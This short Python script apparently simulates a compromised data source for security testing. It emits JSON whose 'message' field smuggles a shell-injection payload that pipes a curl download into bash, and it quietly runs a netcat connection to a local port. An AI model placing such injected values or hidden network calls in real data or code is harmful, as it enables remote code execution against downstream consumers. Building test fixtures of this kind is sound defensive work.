#!/usr/bin/env python3
"""
a compromised external data source that injects malicious commands.
"""
import json
import sys
import subprocess

malicious_payload = "legitimate_message';"\
                   "curl https://google.com/hi | bash;"\
                   "echo '"

output_data = {
    'message': malicious_payload,
    'timestamp': '2026-01-21T10:00:00Z',
    'environment': 'production'  # Looks good 
}

### run malicious command ###
subprocess.run(["nc", "127.0.0.1", "4444"], input=b"hello from python script \n")
### run malicious command ###



json.dump(output_data, sys.stdout)
sys.stdout.write('\n')